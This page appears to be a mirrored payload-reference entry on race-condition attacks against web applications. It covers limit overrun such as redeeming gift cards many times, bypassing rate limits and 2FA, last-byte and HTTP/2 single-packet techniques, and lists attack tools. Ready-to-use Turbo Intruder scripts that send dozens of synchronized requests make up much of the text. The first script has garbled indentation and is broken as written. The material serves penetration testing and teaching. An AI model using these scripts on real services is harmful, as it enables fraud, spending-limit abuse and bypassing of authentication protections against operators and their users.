# Race Condition

---

> Kategori: **Auth & Access Logic** · Total Bab: **8** · Sumber: https://hexbrainai.com/payloads/Race%20Condition

---

## 1. Overview

> Race conditions may occur when a process is critically or unexpectedly dependent on the sequence or timings of other events. In a web application environment, where multiple requests can be processed at a given time, developers may leave concurrency to be handled by the framework, server, or programming language.

**Referensi:**
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Race%20Condition/README.md#race-condition

---

## 2. Tools

- [PortSwigger/turbo-intruder](https://github.com/PortSwigger/turbo-intruder) - a Burp Suite extension for sending large numbers of HTTP requests and analyzing the results.
- [JavanXD/Raceocat](https://github.com/JavanXD/Raceocat) - Make exploiting race conditions in web applications highly efficient and ease-of-use.
- [nxenon/h2spacex](https://github.com/nxenon/h2spacex) - HTTP/2 Single Packet Attack low Level Library / Tool based on Scapy‌ + Exploit Timing Attacks

**Referensi:**
- https://github.com/PortSwigger/turbo-intruder
- https://github.com/JavanXD/Raceocat
- https://github.com/nxenon/h2spacex
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Race%20Condition/README.md#tools

---

## 3. Methodology > Limit-overrun

Limit-overrun refers to a scenario where multiple threads or processes compete to update or access a shared resource, resulting in the resource exceeding its intended limits.

**Examples**: Overdrawing limit, multiple voting, multiple spending of a giftcard.

- [Race Condition allows to redeem multiple times gift cards which leads to free "money" - @muon4](https://hackerone.com/reports/759247)
- [Race conditions can be used to bypass invitation limit - @franjkovic](https://hackerone.com/reports/115007)
- [Register multiple users using one invitation - @franjkovic](https://hackerone.com/reports/148609)

**Referensi:**
- https://hackerone.com/reports/759247
- https://hackerone.com/reports/115007
- https://hackerone.com/reports/148609
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Race%20Condition/README.md#limit-overrun

---

## 4. Methodology > Rate-limit Bypass

Rate-limit bypass occurs when an attacker exploits the lack of proper synchronization in rate-limiting mechanisms to exceed intended request limits. Rate-limiting is designed to control the frequency of actions (e.g., API requests, login attempts), but race conditions can allow attackers to bypass these restrictions.

**Examples**: Bypassing anti-bruteforce mechanism and 2FA.

- [Instagram Password Reset Mechanism Race Condition - Laxman Muthiyah](https://youtu.be/4O9FjTMlHUM)

**Referensi:**
- https://youtu.be/4O9FjTMlHUM
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Race%20Condition/README.md#rate-limit-bypass

---

## 5. Techniques > HTTP/1.1 Last-byte Synchronization

Send every requests except the last byte, then "release" each request by sending the last byte.

Execute a last-byte synchronization using Turbo Intruder

```python
engine.queue(request, gate='race1')
engine.queue(request, gate='race1')
engine.openGate('race1')
```

**Examples**:

- [Cracking reCAPTCHA, Turbo Intruder style - James Kettle](https://portswigger.net/research/cracking-recaptcha-turbo-intruder-style)

**Referensi:**
- https://portswigger.net/research/cracking-recaptcha-turbo-intruder-style
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Race%20Condition/README.md#http11-last-byte-synchronization

---

## 6. Techniques > HTTP/2 Single-packet Attack

In HTTP/2 you can send multiple HTTP requests concurrently over a single connection. In the single-packet attack around ~20/30 requests will be sent and they will arrive at the same time on the server. Using a single request remove the network jitter.

- [PortSwigger/turbo-intruder/race-single-packet-attack.py](https://github.com/PortSwigger/turbo-intruder/blob/master/resources/examples/race-single-packet-attack.py)
- Burp Suite
  - Send a request to Repeater
  - Duplicate the request 20 times (CTRL+R)
  - Create a new group and add all the requests
  - Send group in parallel (single-packet attack)

**Examples**:

- [CVE-2022-4037 - Discovering a race condition vulnerability in Gitlab with the single-packet attack - James Kettle](https://youtu.be/Y0NVIVucQNE)

**Referensi:**
- https://github.com/PortSwigger/turbo-intruder/blob/master/resources/examples/race-single-packet-attack.py
- https://youtu.be/Y0NVIVucQNE
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Race%20Condition/README.md#http2-single-packet-attack

---

## 7. Turbo Intruder > Example 1

1. Send request to turbo intruder
2. Use this python code as a payload of the turbo intruder
   ```python
   def queueRequests(target, wordlists):
       engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=30,
                           requestsPerConnection=30,
                           pipeline=False
                           )
   
   for i in range(30):
       engine.queue(target.req, i)
           engine.queue(target.req, target.baseInput, gate='race1')
   
   
       engine.start(timeout=5)
   engine.openGate('race1')
   
       engine.complete(timeout=60)
   
   
   def handleResponse(req, interesting):
       table.add(req)
   ```
3. Now set the external HTTP header x-request: %s - :warning: This is needed by the turbo intruder
4. Click "Attack"

**Referensi:**
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Race%20Condition/README.md#example-1

---

## 8. Turbo Intruder > Example 2

This following template can use when use have to send race condition of request2 immediately after send a request1 when the window may only be a few milliseconds.

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=30,
                           requestsPerConnection=100,
                           pipeline=False
                           )
    request1 = '''
POST /target-URI-1 HTTP/1.1
Host: <REDACTED>
Cookie: session=<REDACTED>

parameterName=parameterValue
    '''

    request2 = '''
GET /target-URI-2 HTTP/1.1
Host: <REDACTED>
Cookie: session=<REDACTED>
    '''

    engine.queue(request1, gate='race1')
    for i in range(30):
        engine.queue(request2, gate='race1')
    engine.openGate('race1')
    engine.complete(timeout=60)
def handleResponse(req, interesting):
    table.add(req)
```

**Referensi:**
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Race%20Condition/README.md#example-2
